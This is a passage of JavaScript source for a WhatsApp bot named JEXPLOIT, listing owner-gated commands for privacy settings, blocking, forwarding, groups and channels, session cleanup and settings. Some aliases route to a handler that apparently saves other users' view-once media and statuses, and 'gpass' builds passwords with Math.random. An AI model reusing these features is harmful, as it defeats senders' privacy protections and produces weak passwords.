    let data = JSON.parse(fs.readFileSync(ownerFile));
    
    if (data.owner && data.owner.includes(userJid)) {
        data.owner = data.owner.filter(id => id !== userJid);
        fs.writeFileSync(ownerFile, JSON.stringify(data, null, 2));
        reply(`✅ ${userJid} removed from owners list`);
    } else {
        reply(`❌ ${userJid} not found in owners list`);
    }
    break;
}
case 'listowner': {
    let data = JSON.parse(fs.readFileSync(ownerFile));
    const ownerList = data.owner || [];
    
    if (ownerList.length === 0) return reply('No owners found');
    
    let message = `👑 *OWNERS LIST*\n\n`;
    const mentions = [];
    
    ownerList.forEach((user, index) => {
        message += `${index + 1}. ${user}\n`;
        mentions.push(user);
    });
    message += `\n📊 Total: ${ownerList.length} owner(s)`;
    
    await conn.sendMessage(m.chat, {
        text: message,
        mentions: mentions
    }, { quoted: m });
    break;
}
case "setownernumber": {
    if (!Access) return reply(mess.owner);
    
    if (args.length < 1) return reply(`Example: ${prefix + command} 25675558536.`);

    // Join all arguments to capture the full number including spaces
    let fullInput = args.join(' ');
    let newNumber = fullInput.replace(/\D/g, '');

    console.log(`Input: ${fullInput}, Extracted Number: ${newNumber}`); // Debug log

    if (newNumber.startsWith('0')) {
        return reply("⚠️ Phone numbers should not start with *0*. Use the full international format (e.g., *256...* instead of *07...*)");
    }

    if (newNumber.length < 5 || newNumber.length > 15) {
        return reply(`⚠️ Please provide a valid phone number (5-15 digits)\n\nYou provided: ${newNumber.length} digits: ${newNumber}`);
    }

    // Store the old number for comparison
    const oldNumber = await db.get(botNumber, 'ownernumber', 'Not set');
    await db.set(botNumber, 'ownernumber', newNumber);

    // Update owner array in database
    const newOwnerJid = newNumber + "@s.whatsapp.net";
    const currentOwners = await db.get(botNumber, 'owners', []);
    if (!currentOwners.includes(newOwnerJid)) {
        currentOwners.push(newOwnerJid);
        await db.set(botNumber, 'owners', currentOwners);
    }

    // Update global for current session
    global.owner = [newOwnerJid];

    // Add to sudo if not already there
    const currentSudo = await db.getSudo(botNumber);
    if (!currentSudo.includes(newOwnerJid)) {
        await db.addSudo(botNumber, newOwnerJid);
    }

    reply(`✅ Owner number set to: ${newNumber}`);
    break;
}
case "setownername": {
    if (!Access) return reply(mess.owner);
    
    if (!text) {
        const currentName = await db.get(botNumber, 'ownername', 'Not set');
        return reply(`*SET OWNER NAME*\n\n*Usage:* ${prefix}setownername [new owner name]\n*Example:* ${prefix}setownername Kelvin Tech\n\n*Current owner name:* ${currentName}`);
    }

    try {
        // Validate name length
        if (text.length > 30) {
            return reply('❌ *Owner name too long!* Maximum 30 characters allowed.');
        }
        
        if (text.length < 2) {
            return reply('❌ *Owner name too short!* Minimum 2 characters required.');
        }

        // Set the new owner name in SQLite
        await db.set(botNumber, 'ownername', text.trim());

        // Update global for current session
        global.ownername = text.trim();

        reply(`✅ Owner name set to: ${text.trim()}`);

    } catch (error) {
        console.error('Error in setownername command:', error);
        reply('❌ *Failed to update owner name.* Please try again.');
    }
    
}
break
case 'checkchannel': case 'idch': {
if (!text) return reply("*channel link*")
if (!text.includes("https://whatsapp.com/channel/")) return reply("*In valid link*")
let result = text.split('https://whatsapp.com/channel/')[1]
let res = await conn.newsletterMetadata("invite", result)
let Devkevin = `
* *ID :* ${res.id}
* *Nama :* ${res.name}
* *Total followers :* ${res.subscribers}
* *Status :* ${res.state}
* *Verified :* ${res.verification == "VERIFIED" ? "*Verified*" : "*No*"}
`
return reply(Devkevin)
}
break
case 'createchannel': 
case 'createch': {
    if (!Access) return m.reply(mess.owner);
    let parts = text.split('|');
    let channelName = parts[0]?.trim();
    let channelDesc = parts[1]?.trim() || '';
    if (!channelName) {
        return m.reply(`Example: 
${prefix + command} *ChannelName|ChannelDesc*`)}
    try {
        const metadata = await conn.newsletterCreate(channelName, channelDesc);
        console.log(metadata);
        console.log('Channel metadata:', JSON.stringify(metadata, null, 2));
        let channelId;
        if (metadata && metadata.channelId) {
            channelId = metadata.channelId;
        } else if (metadata && metadata.id) {
            channelId = metadata.id;
        } else if (metadata && metadata.channel && metadata.channel.id) {
            channelId = metadata.channel.id;
        } else if (typeof metadata === 'string') {
            channelId = metadata;
        } else {
            const findId = (obj) => {
                if (!obj || typeof obj !== 'object') return null;
                for (const key in obj) {
                    if (key === 'id' || key === 'channelId' || key.toLowerCase().includes('id')) {
                        return obj[key];
                    }
                    if (typeof obj[key] === 'object') {
                        const nestedId = findId(obj[key]);
                        if (nestedId) return nestedId;
                    }
                }
                return null;
            };      
            channelId = findId(metadata);
        }
        if (!channelId) {
            console.warn('Warning: ChannelId tidak ditemukan di response, menggunakan fallback...');
            channelId = "unknown-channel-id";
        }
        let successDetails = [];
        successDetails.push(`✅ Channel "${channelName}" `);
        if (channelDesc) {
            successDetails.push(`✅ Description Added`);
        }
        successDetails.push(`\nID Channel: ${channelId}`);
        await conn.sendMessage(m.chat, {
            text: successDetails.join('\n')
        });
    } catch (error) {
        console.error('Error creating channel:', error);
        m.reply(`${error.message}`);
    }
}
break
case "online": {
    if (!Access) return reply(mess.owner);
    if (!text) return reply(`Options: all/match_last_seen\nExample: ${prefix + command} all`);

    const validOptions = ["all", "match_last_seen"];
    if (!validOptions.includes(args[0])) return reply("Invalid option");

    await conn.updateOnlinePrivacy(text);
    await reply(mess.done);
}
break
case "readreceipts": {
if (!Access) return reply(mess.owner);
    if (!text) return reply(`Options: all/none\nExample: ${prefix + command} all`);

    const validOptions = ["all", "none"];
    if (!validOptions.includes(args[0])) return reply("Invalid option");

    await conn.updateReadReceiptsPrivacy(text);
    await reply(mess.done);
}
break
case "setpp": {
    if (!Access) return reply(mess.owner);
    if (!quoted) return reply(`*Send or reply to an image With captions ${prefix + command}*`);
    if (!/image/.test(mime)) return reply(`*Send or reply to an image With captions ${prefix + command}*`);
    if (/webp/.test(mime)) return reply(`*Send or reply to an image With captions ${prefix + command}*`);

    const medis = await conn.downloadAndSaveMediaMessage(quoted, "ppbot.jpeg");

    if (args[0] === "full") {
      const { img } = await generateFullProfilePic(medis);
      await conn.query({
        tag: "iq",
        attrs: {
          to: botNumber,
          type: "set",
          xmlns: "w:profile:picture",
        },
        content: [
          {
            tag: "picture",
            attrs: {
              type: "image",
            },
            content: img,
          },
        ],
      });
      fs.unlinkSync(medis);
      reply(mess.done);
    } else {
      await conn.updateProfilePicture(botNumber, {
        url: medis,
      });
      fs.unlinkSync(medis);
      reply(mess.done);
    }
}
break
case "setprofilename": {
    try {
        const sender = m.sender;
        const isOwner = global.owner.includes(sender.replace(/[^0-9]/g, '') + '@s.whatsapp.net');
        
        if (!Access) return reply(mess.owner);

        if (!text) {
            return m.reply(`⚠️ Please provide a name!\n\nUsage: *${prefix}case <new_profile_name>*\nExample: *${prefix} Kevin Dev*`);
        }

        // Limit name length to prevent errors
        if (text.length > 25) {
            return m.reply(`❌ Name too long! Maximum 25 characters allowed.`);
        }

        // Set the profile name
        await conn.updateProfileName(text);
        
        // Send success message
        await m.reply(`✅ Profile name updated successfully!\n\nNew Name: *${text}*`);
     
        await conn.sendMessage(m.chat, { 
            react: { 
                text: '✅', 
                key: m.key 
            } 
        });

        console.log(`Profile name changed to: ${text} by ${sender}`);

    } catch (error) {
        console.error('Error in case command:', error);
        m.reply(`❌ Failed to update profile name: ${error.message}`);
    }
}
break
case 'forward': {
    if (!Access) return reply(mess.owner);

    if (!m.quoted) return reply("❌ Please reply to a message, image, or video you want to forward.");

    if (!text) return reply(`❌ Please provide a phone number.\n\n*Usage:* ${prefix}forward 2567xxxxxxx\n*Note:* You can also tag a user.`);

    let targetJid;
    if (m.mentionedJid[0]) {
        targetJid = m.mentionedJid[0];
    } else {
        let number = text.replace(/[^0-9]/g, '');
        if (number.length < 7) return reply("❌ The number provided is too short.");
        targetJid = number + '@s.whatsapp.net';
    }

    try {
        await conn.sendMessage(m.chat, { react: { text: "⏳", key: m.key } });

        let fullMsg = m.quoted.vM || m.quoted.fakeObj || m.quoted;

        await conn.copyNForward(targetJid, fullMsg, true);

        reply(`✅ Successfully forwarded to @${targetJid.split('@')[0]}`);
        await conn.sendMessage(m.chat, { react: { text: "🚀", key: m.key } });

    } catch (error) {
        console.error('Forward Error:', error);
        reply("Failed to forward. The number might be incorrect or not registered on WhatsApp.");
        await conn.sendMessage(m.chat, { react: { text: "❌", key: m.key } });
    }
}
break
case "setabout": {
    try {
        const sender = m.sender;
        
        if (!Access) return reply(mess.owner);

        if (!text) {
            return m.reply(`⚠️ Please provide an about text!\n\nUsage: *${prefix}setabout <text>*\nExample: *${prefix}setabout Welcome to my bot!*`);
        } 
        if (text.length > 139) {
            return m.reply(`❌ About text too long! Maximum 139 characters allowed.`);
        }

        // Set the profile about/status
        await conn.updateProfileStatus(text);
        
        // Send success message
        await m.reply(`✅ About/Status updated successfully!\n\nNew About: *${text}*`);
        await conn.sendMessage(m.chat, { 
            react: { 
                text: '✅', 
                key: m.key 
            } 
        });

        console.log(`Profile about changed to: ${text} by ${sender}`);

    } catch (error) {
        console.error('Error in setabout command:', error);
        m.reply(`❌ Failed to update about: ${error.message}`);
    }
  
}
break
case "lastseen": {
    if (!Access) return reply(mess.owner);
    if (!text) return reply(`*Usage:* ${prefix + command} [option]\n\n*Options:* all, contacts, contact_blacklist, none\n*Example:* ${prefix + command} all`);

    const validOptions = ["all", "contacts", "contact_blacklist", "none"];
    const option = args[0].toLowerCase();

    if (!validOptions.includes(option)) {
        return reply(`❌ *Invalid option!*\n\nValid options: ${validOptions.join(', ')}\nExample: ${prefix + command} all`);
    }

    try {
        await conn.updateLastSeenPrivacy(option);
        reply(`✅ *Last seen privacy set to:* ${option.toUpperCase()}\n\n`);
    } catch (error) {
        console.error('Error setting last seen privacy:', error);
        reply('❌ *Failed to update last seen settings.* Please try again.');
    }
   
}
break
case "gcprivacy":
case "gcaddprivacy": {
    if (!Access) return reply(mess.owner);
    if (!text) return reply(`*Usage:* ${prefix + command} [option]\n\n*Options:* all, contacts, contact_blacklist\n*Example:* ${prefix + command} all`);

    const validOptions = ["all", "contacts", "contact_blacklist"];
    const option = args[0].toLowerCase();

    if (!validOptions.includes(option)) {
        return reply(`❌ *Invalid option!*\n\nValid options: ${validOptions.join(', ')}\nExample: ${prefix + command} all`);
    }

    try {
        await conn.updateGroupsAddPrivacy(option);
        reply(`✅ *Group add privacy set to:* ${option.toUpperCase()}\n\n`);
    } catch (error) {
        console.error('Error setting group add privacy:', error);
        reply('❌ *Failed to update group add settings.* Please try again.');
    }
}
break 
case "delete":
case "del": {
if (!Access) return reply(mess.owner);
    if (!m.quoted) return reply(`*Please reply to a message*`);

    try {
     
      await conn.sendMessage(m.chat, {
        delete: {
          remoteJid: m.quoted.fakeObj.key.remoteJid,
          fromMe: m.quoted.fakeObj.key.fromMe,
          id: m.quoted.fakeObj.key.id,
          participant: m.quoted.fakeObj.participant,
        }
      });

      
      await conn.sendMessage(m.chat, {
        delete: {
          remoteJid: m.key.remoteJid,
          fromMe: m.key.fromMe,
          id: m.key.id,
          participant: m.key.participant,
        }
      });

    } catch (err) {
      console.error(err);
      reply("⚠️ Failed to delete message.");
   }

}
break
case "react": {
if (!Access) return reply(mess.owner);
    if (!args) return reply(`*Reaction emoji needed*\n Example .react 🤔`);

    const reactionMessage = {
      react: {
        text: args[0],
        key: { remoteJid: m.chat, fromMe: true, id: quoted.id },
      },
    };
    conn.sendMessage(m.chat, reactionMessage);
}
break
case 'vv2': case 'rvo': case 'retrieve': case 'readvo': case 'readviewonce':
case 'vv': case 'vvhere':
case 'save': case 'savestatus': case 'statussave': case 'ssave': case 'sv':
case 'vvsend': case 'savesend': case 'sendto':
case 'replysave': case 'replyforward':
case 'antiviewonce': case 'antivv': case 'autovv':
case 'autosavestatus': case 'autosavestatuses': {
    await handleSaveMediaCommand(conn, m, { command, args, Access, botNumber, prefix, reply, mess });
}
break
case 'creategc': 
case 'creategroup': {
if (!Access) return reply(mess.owner)
if (!args.join(" ")) return reply(`*Example: ${prefix + command} Jexploit updats*`);
try {
let cret = await conn.groupCreate(args.join(" "), [])
let response = await conn.groupInviteCode(cret.id)
const teksop = `     「 Create Group 」

▸ Name : ${cret.subject}
▸ Owner : @${cret.owner.split("@")[0]}
▸ Creation : ${moment(cret.creation * 1000).tz("Asia/Kolkata").format("DD/MM/YYYY HH:mm:ss")}

https://chat.whatsapp.com/${response}`
conn.sendMessage(m.chat, { text:teksop, mentions: await conn.parseMention(teksop)}, {quoted:m})
} catch {
	reply(mess.done)
	}
}
break
case "gpass": {
let length = text ? parseInt(text) : 12;
    let chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*()_+";
    let pass = "";
    for (let i = 0; i < length; i++) {
      pass += chars.charAt(Math.floor(Math.random() * chars.length));
    }
    
    try {
      conn.sendMessage(m.chat, { text: pass }, { quoted: m });
    } catch (error) {
      console.error('Error generating password:', error);
      reply('An error occurred while generating the password.');
    }
}
break
case "public": {
if (!Access) return reply(mess.owner) 
conn.public = true
await db.set(botNumber, 'mode', 'public');
reply(`*${global.botname} successfully changed to public mode*.`)
}
break
case "listblocked": {
if (!Access) return reply(mess.owner);

    try {
      const blockedList = await conn.fetchBlocklist();

      if (!blockedList.length) {
        return reply('✅ No contacts are currently blocked.');
      }

      let blockedUsers = blockedList.map((user, index) => `🔹 *${index + 1}.* @${user.split('@')[0]}`).join('\n');

      await conn.sendMessage(m.chat, {
        text: `🚫 *Blocked Contacts:*\n\n${blockedUsers}`,
        mentions: blockedList
      }, { quoted: m });

    } catch (error) {
      reply('⚠️ Unable to fetch blocked contacts.');
  }
}
break
case "block": {
    if (!Access) return reply(mess.owner);

    const targets = new Set();

    if (m.mentionedJid && m.mentionedJid.length > 0) {
        m.mentionedJid.forEach(jid => targets.add(jid));
    }

    if (m.quoted) {
        targets.add(m.quoted.sender);
    }

    if (text) {
        const words = text.split(/[\s,]+/);
        words.forEach(word => {
            let digits = word.replace(/[^0-9]/g, '');
            if (digits.length >= 7) {
                targets.add(digits + '@s.whatsapp.net');
            }
        });
    }

    if (targets.size === 0) {
        return reply("Please tag someone, reply to a message, or type a phone number to block.");
    }

    const success = [];
    const failed = [];

    // Processing the block list
    for (let jid of targets) {
        let cleanJid = jid.split(':')[0].includes('@') ? jid.split(':')[0] : jid;

        if (cleanJid === botNumber) continue; // Don't block yourself

        try {
            await conn.updateBlockStatus(cleanJid, "block");
            success.push(cleanJid);
        } catch (err) {
            console.error(`Block failed for ${cleanJid}:`, err);
            failed.push(cleanJid);
        }
    }

    // Prepare response
    let responseText = "";
    if (success.length > 0) {
        responseText += `✅ *Blocked (${success.length}):*\n` + 
                        success.map(j => `• @${j.split('@')[0]}`).join('\n');
    }
    if (failed.length > 0) {
        if (responseText) responseText += "\n\n";
        responseText += `❌ *Failed (${failed.length}):*\n` + 
                        failed.map(j => `• @${j.split('@')[0]}`).join('\n');
    }

    await conn.sendMessage(m.chat, {
        text: responseText.trim(),
        mentions: [...success, ...failed]
    }, { quoted: m });
}
break;
case 'unblock': {
    if (!Access) return reply(mess.owner);
    const targets = new Set();

    if (m.mentionedJid && m.mentionedJid.length > 0) {
        m.mentionedJid.forEach(jid => targets.add(jid));
    }
    if (m.quoted) targets.add(m.quoted.sender);
    if (text) {
        const words = text.split(/[\s,]+/);
        words.forEach(word => {
            let digits = word.replace(/[^0-9]/g, '');
            if (digits.length >= 7) targets.add(digits + '@s.whatsapp.net');
        });
    }

    if (targets.size === 0) return reply("Who should I unblock?");

    for (let jid of targets) {
        let cleanJid = jid.split(':')[0];
        try {
            await conn.updateBlockStatus(cleanJid, "unblock");
        } catch (e) {}
    }
    reply(`✅ Unblock process finished.`);
}
break
case "restart":
case "reboot": {
    if (!Access) return reply(mess.owner);
    
    try {
        await reply(`*Restarting ${global.botname} Bot...*\n\nPlease wait 10-15 seconds for the bot to restart.`);
        
        await sleep(2000);
        
        if (conn && typeof conn.end === 'function') {
            await conn.end();
        }
        
        console.log(chalk.yellow.bold(`Bot restart initiated by ${pushname} (${m.sender})`));
        
        // Restart the process
        process.exit(0);
        
    } catch (error) {
        console.error('Error during restart:', error);
        reply('❌ *Failed to restart bot.* Please restart manually.');
    }
}
break
case "addignorelist": {
if (!Access) return reply(mess.owner);

    let mentionedUser = m.mentionedJid && m.mentionedJid[0];
    let quotedUser = m.quoted && m.quoted.sender;
    let userToAdd = mentionedUser || quotedUser || m.chat;

    if (!userToAdd) return reply('Mention a user, reply to their message, or provide a phone number to ignore.');

    let blacklist = loadBlacklist();
    if (!blacklist.blacklisted_numbers.includes(userToAdd)) {
        blacklist.blacklisted_numbers.push(userToAdd);
        reply(`${userToAdd} added to the ignore list.`);
    } else {
        reply(`${userToAdd} is already ignored.`);
    }
}
break
case "delignorelist": {
    if (!Access) return reply(mess.owner);

    let mentionedUser = m.mentionedJid && m.mentionedJid[0];
    let quotedUser = m.quoted && m.quoted.sender;
    let userToRemove = mentionedUser || quotedUser || m.chat;

    if (!userToRemove) return reply('Mention a user, reply to their message, or provide a phone number to remove from the ignore list.');

    let blacklist = loadBlacklist();
    let index = blacklist.blacklisted_numbers.indexOf(userToRemove);
    if (index !== -1) {
        blacklist.blacklisted_numbers.splice(index, 1);
        reply(`${userToRemove} removed from the ignore list.`);
    } else {
        reply(`${userToRemove} is not in the ignore list.`);
    }
}
break
case "listignored": {
let blacklist = loadBlacklist();
    if (blacklist.blacklisted_numbers.length === 0) {
        reply('The ignore list is empty.');
    } else {
        reply(`Ignored users/chats:\n${blacklist.blacklisted_numbers.join('\n')}`);
    }
}
break
case "deletejunk": 
case "deljunk": {
if (!Access) return reply(mess.owner);
    fsp.readdir("./session", async function (err, files) {
      if (err) {
        console.log("Unable to scan directory: " + err);
        return reply("Unable to scan directory: " + err);
      }
      let filteredArray = await files.filter(
        (item) =>
          item.startsWith("pre-key") ||
          item.startsWith("sender-key") ||
          item.startsWith("session-") ||
          item.startsWith("app-state")
      );
      console.log(filteredArray.length);
      await sleep(2000);
      reply(`*Clearing ${filteredArray.length} junk files in the session folder...*`);
      await filteredArray.forEach(function (file) {
        fs.unlinkSync(`./session/${file}`);
      });
      await sleep(2000);
      reply("*Successfully cleared all the junk files in the session's folder*");
    });

    const tmpDir = path.resolve("./tmp");
    fsp.readdir(tmpDir, async function (err, files) {
      if (err) {
        console.log("Unable to scan directory: " + err);
        return reply("Unable to scan directory: " + err);
      }
      let junkFiles = files.filter(
        (item) =>
          item.endsWith("gif") ||
          item.endsWith("png") || 
          item.endsWith("mp3") ||
          item.endsWith("mp4") || 
          item.endsWith("opus") || 
          item.endsWith("jpg") ||
          item.endsWith("webp") ||
          item.endsWith("webm") ||
          item.endsWith("zip")
      );
      console.log(junkFiles.length);
      await sleep(2000);
      reply(`*Clearing ${junkFiles.length} junk files in the tmp folder...*`);
      await junkFiles.forEach(function (file) {
        fs.unlinkSync(`${tmpDir}/${file}`);
      });
      await sleep(2000);
      reply("*Successfully cleared all the junk files in the tmp folder*");
    });
}
break
case "cleansession":
case "cleanjunk":
case "clean": {
    if (!Access) return reply(mess.owner);
    
    try {
        reply("*Starting session cleanup...*");
        
        // Clean session files using your function
        cleaningSession("./session");
        
        // Wait and send success message
        setTimeout(() => {
            reply("✅ *Session files cleaned successfully!*\n\n" +
                  "• Removed old session files (>2 hours)\n" +
                  "• Preserved credentials (creds.json)\n" +
                  "• Temporary files cleared");
        }, 2000);
        
    } catch (error) {
        console.error("Error in cleansession command:", error);
        reply("*Error: " + error.message + "*");
    }
    
}
break
case 'autoviewstatus':
case 'viewstatus': {
    if (!Access) return reply(mess.owner);
    
    const mode = args[0]?.toLowerCase();
    if (!mode || !['on', 'off'].includes(mode)) {
        const current = await db.get(botNumber, 'autoviewstatus', false);
        return reply(`Usage: ${prefix}autoviewstatus <on/off>\n\nCurrent: ${current ? 'ON ✅' : 'OFF ❌'}`);
    }
    
    const boolValue = mode === 'on';
    await db.set(botNumber, 'autoviewstatus', boolValue);
    reply(`✅ Auto-view status ${boolValue ? 'enabled' : 'disabled'}`);
    break;
}
case 'autoreactstatus':
case 'reactstatus': {
    if (!Access) return reply(mess.owner);
    
    const mode = args[0]?.toLowerCase();
    if (!mode || !['on', 'off'].includes(mode)) {
        const current = await db.get(botNumber, 'autoreactstatus', false);
        return reply(`Usage: ${prefix}autoreactstatus <on/off>\n\nCurrent: ${current ? 'ON ✅' : 'OFF ❌'}`);
    }
    
    const boolValue = mode === 'on';
    await db.set(botNumber, 'autoreactstatus', boolValue);
    reply(`✅ Auto-react status ${boolValue ? 'enabled' : 'disabled'}`);
    break;
}
case 'statusemoji':
case 'setstatusemoji': {
    if (!Access) return reply(mess.owner);
    
    const emoji = args[0];
    if (!emoji) {
        const current = await db.get(botNumber, 'statusemoji', '💚');
        return reply(`Usage: ${prefix}statusemoji <emoji>\n\nCurrent: ${current}\nExample: ${prefix}statusemoji ❤️`);
    }
    
    await db.set(botNumber, 'statusemoji', emoji);
    reply(`✅ Status reaction emoji set to: ${emoji}`);
    break;
}
case 'welcome': {
    if (!m.isGroup) return reply(mess.group);
    if (!m.isAdmin && !Access) return reply(mess.notadmin);
    
    const mode = args[0]?.toLowerCase();
    if (!mode || !['on', 'off'].includes(mode)) {
        const current = await db.getGroupSetting(botNumber, m.chat, 'welcome', false);
        return reply(`❌ Usage: ${prefix}welcome <on/off>\n\nCurrent: ${current ? 'ON ✅' : 'OFF ❌'}`);
    }
    
    const boolValue = mode === 'on';
    await db.setGroupSetting(botNumber, m.chat, 'welcome', boolValue);
    reply(`✅ Welcome messages ${boolValue ? 'enabled' : 'disabled'} for this group`);
    break;
}
case 'adminevent': {
    if (!Access) return reply(mess.owner);
    
    const mode = args[0]?.toLowerCase();
    if (!mode || !['on', 'off'].includes(mode)) {
        const current = await db.get(botNumber, 'adminevent', false);
        return reply(`❌ Usage: ${prefix}adminevent <on/off>\n\nCurrent: ${current ? 'ON ✅' : 'OFF ❌'}`);
    }
    
    const boolValue = mode === 'on';
    await db.set(botNumber, 'adminevent', boolValue);
    reply(`✅ Admin event notifications ${boolValue ? 'enabled' : 'disabled'}`);
    break;
}
case 'anticall': {
    if (!Access) return reply(mess.owner);
    
    const mode = args[0]?.toLowerCase();
    const action = args[1]?.toLowerCase();
    
    // Show help if no arguments
    if (!mode) {
        const current = await db.get(botNumber, 'anticall', 'off');
        return reply(`*ANTICALL*\n\n` +
            `• ${prefix}anticall decline on\n` +
            `• ${prefix}anticall decline off\n` +
            `• ${prefix}anticall block on\n` +
            `• ${prefix}anticall block off\n\n` +
            `Current: ${current}`);
    }
    
    // Handle decline mode
    if (mode === 'decline') {
        if (action === 'on') {
            await db.set(botNumber, 'anticall', 'decline');
            return reply('✅ *Successfully enabled anticall decline mode*');
        }
        if (action === 'off') {
            await db.set(botNumber, 'anticall', 'off');
            return reply('❌ Anticall OFF');
        }
    }
    
    // Handle block mode
    if (mode === 'block') {
        if (action === 'on') {
            await db.set(botNumber, 'anticall', 'block');
            return reply('✅ *Successfully enabled anticall block mode*');
        }
        if (action === 'off') {
            await db.set(botNumber, 'anticall', 'off');
            return reply('✅ Successfully disabled anticall*');
        }
    }
    
    // Invalid command
    reply('❌ Use: .anticall decline on/off or .anticall block on/off');
    break;
}
case "settings":
case "botsettings":
case "status": {
    if (!Access) return reply(mess.owner);
    
    // Fetch all settings from SQLite
    const [
        prefix,
        mode,
        alwaysonline,
        antidelete,
        antideletestatus,
        antiedit,
        anticall,
        antilinkdelete,
        antilinkaction,
        antibadword,
        antibadwordaction,
        antitag,
        antitagaction,
        autorecording,
        autoTyping,
        autoread,
        autoreact,
        AI_CHAT_TEXT,
        AI_CHAT_VOICE,
        autoviewstatus,
        autoreactstatus,
        statusemoji,
        welcome,
        adminevent,
        antiviewonce,
        autosavestatus,
        menuStyleDb,
        ownername,
        ownernumber,
        botname,
        botversion
    ] = await Promise.all([
        db.get(botNumber, 'prefix', '.'),
        db.get(botNumber, 'mode', 'public'),
        db.get(botNumber, 'alwaysonline', false),
        db.get(botNumber, 'antidelete', 'off'),
        db.get(botNumber, 'antideletestatus', false),
        db.get(botNumber, 'antiedit', 'off'),
        db.get(botNumber, 'anticall', 'off'),
        db.get(botNumber, 'antilink', false),
        db.get(botNumber, 'antilinkaction', 'delete'),
        db.get(botNumber, 'antibadword', false),
        db.get(botNumber, 'antibadwordaction', 'delete'),
        db.get(botNumber, 'antitag', false),
        db.get(botNumber, 'antitagaction', 'delete'),
        db.get(botNumber, 'autorecording', false),
        db.get(botNumber, 'autoTyping', false),
        db.get(botNumber, 'autoread', false),
        db.get(botNumber, 'autoreact', false),
        db.get(botNumber, 'AI_CHAT_TEXT', false),
        db.get(botNumber, 'AI_CHAT_VOICE', false),
        db.get(botNumber, 'autoviewstatus', false),
        db.get(botNumber, 'autoreactstatus', false),
        db.get(botNumber, 'statusemoji', '💚'),
        db.get(botNumber, 'welcome', false),
        db.get(botNumber, 'adminevent', false),
        db.get(botNumber, 'antiviewonce', false),
        db.get(botNumber, 'autosavestatus', false),
        db.get(botNumber, 'menustyle', 'button'),
        db.get(botNumber, 'ownername', 'Not set'),
        db.get(botNumber, 'ownernumber', 'Not set'),
        db.get(botNumber, 'botname', global.botname || 'JEXPLOIT'),
        db.get(botNumber, 'botversion', global.versions || '1.5.6')
    ]);

    const getStatus = (value, trueText = 'ON', falseText = 'OFF') => value ? trueText : falseText;
    const getModeStatus = (value, offText = 'OFF') => value !== 'off' ? `ON (${value})` : offText;

    let settingsMsg = `⚙️ *Current Bot Settings:*\n\n`;
    settingsMsg += `🔸 *bot name*: ${botname}\n`;
    settingsMsg += `🔸 *version*: ${botversion}\n`;
    settingsMsg += `🔸 *owner name*: ${ownername}\n`;
    settingsMsg += `🔸 *owner number*: ${ownernumber}\n`;
    settingsMsg += `🔸 *prefix*: ${prefix}\n`;
    settingsMsg += `🔸 *mode*: ${mode}\n`;
    settingsMsg += `🔸 *menu style*: ${menuStyleDb}\n`;
    settingsMsg += `🔸 *alwaysonline*: ${getStatus(alwaysonline)}\n`;
    settingsMsg += `🔸 *antidelete*: ${getModeStatus(antidelete)}\n`;
    settingsMsg += `🔸 *antideletestatus*: ${getStatus(antideletestatus)}\n`;
    settingsMsg += `🔸 *antiedit*: ${getModeStatus(antiedit)}\n`;
    settingsMsg += `🔸 *anticall*: ${getModeStatus(anticall)}\n`;
    settingsMsg += `🔸 *antilink*: ${getStatus(antilinkdelete)} ${antilinkdelete ? `(${antilinkaction})` : ''}\n`;
    settingsMsg += `🔸 *antibadword*: ${getStatus(antibadword)} ${antibadword ? `(${antibadwordaction})` : ''}\n`;
    settingsMsg += `🔸 *antitag*: ${getStatus(antitag)} ${antitag ? `(${antitagaction})` : ''}\n`;
    settingsMsg += `🔸 *autorecording*: ${getStatus(autorecording)}\n`;
    settingsMsg += `🔸 *autotyping*: ${getStatus(autoTyping)}\n`;
    settingsMsg += `🔸 *autoread*: ${getStatus(autoread)}\n`;
    settingsMsg += `🔸 *autoreact*: ${getStatus(autoreact)}\n`;
    settingsMsg += `🔸 *chatbot text*: ${getStatus(AI_CHAT_TEXT)}\n`;
    settingsMsg += `🔸 *chatbot voice*: ${getStatus(AI_CHAT_VOICE)}\n`;
    settingsMsg += `🔸 *autoviewstatus*: ${getStatus(autoviewstatus)}\n`;
    settingsMsg += `🔸 *autoreactstatus*: ${getStatus(autoreactstatus)} ${autoreactstatus ? `(${statusemoji})` : ''}\n`;
    settingsMsg += `🔸 *welcome*: ${getStatus(welcome)}\n`;
    settingsMsg += `🔸 *adminevent*: ${getStatus(adminevent)}\n`;
    settingsMsg += `🔸 *antiviewonce*: ${getStatus(antiviewonce)}\n`;
    settingsMsg += `🔸 *autosavestatus*: ${getStatus(autosavestatus)}`;
    
    reply(settingsMsg);
    break;
}
case "getpp": {
    if (!Access) return reply(mess.owner);
    if (!m.quoted) {
        // React with 📷 even if no user is quoted
        await conn.sendMessage(m.chat, {
            react: {
                text: "📷",
                key: m.key
            }
        });
        return reply('Reply to a user to get their profile picture.');
    }

    // React with 📷 emoji to the command message
    await conn.sendMessage(m.chat, {
        react: {
            text: "📷",
            key: m.key
        }
    });

    const userId = m.quoted.sender;

    try {
        const ppUrl = await conn.profilePictureUrl(userId, 'image');

        await conn.sendMessage(m.chat, 
            { 
                image: { url: ppUrl }, 
                caption: `📸 *Profile Picture of:* @${userId.split('@')[0]}`,
                mentions: [ userId ]
            }, { quoted: m }); 
    } catch {
        await conn.sendMessage(m.chat, { 
            image: { url: 'https://cdn.pixabay.com/photo/2015/10/05/22/37/blank-profile-picture-973460_960_720.png?q=60' }, 
            caption: '⚠️ No profile picture found.' 
        }, { quoted: m });
    }
}
break
case "update":
case "botupdate":
case "upgrade": {
    if (!Access) return reply(mess.owner);
    
    try {
        const updateCommand = require('./lib/update');
        await updateCommand(conn, Access, m.chat, m);
    } catch (err) {
        console.error('Update error:', err);
        reply(`*Update failed:* ${err.message}`);
    }
    
}
break
case "pair":
case "addsession": {
    if (!Access) return reply(mess.owner);
    if (!text) return reply(`*Usage:* ${prefix}pair <SESSION_ID>\n\nSESSION_ID must start with JEXPLOIT-BOT~, JEXPLOIT-BOT:~,VESPER-BOT~, VESPER-BOT:~`);

    try {
        await conn.sendMessage(m.chat, { react: { text: '⏳', key: m.key } });
        const { pairSubSession } = require('./lib/subSessions');
        const result = await pairSubSession(text.trim());

        if (result.ok) {
            await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });
            reply(`*Sub-session connected and saved successfully ✅*.`);
        } else {
            await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
            reply(`❌ *Pairing failed*\n\n${result.reason}`);
        }
    } catch (err) {
        console.error('pair command error:', err);
        reply(`❌ *Pairing failed:* ${err.message}`);
    }
}
break
case "sessions": {
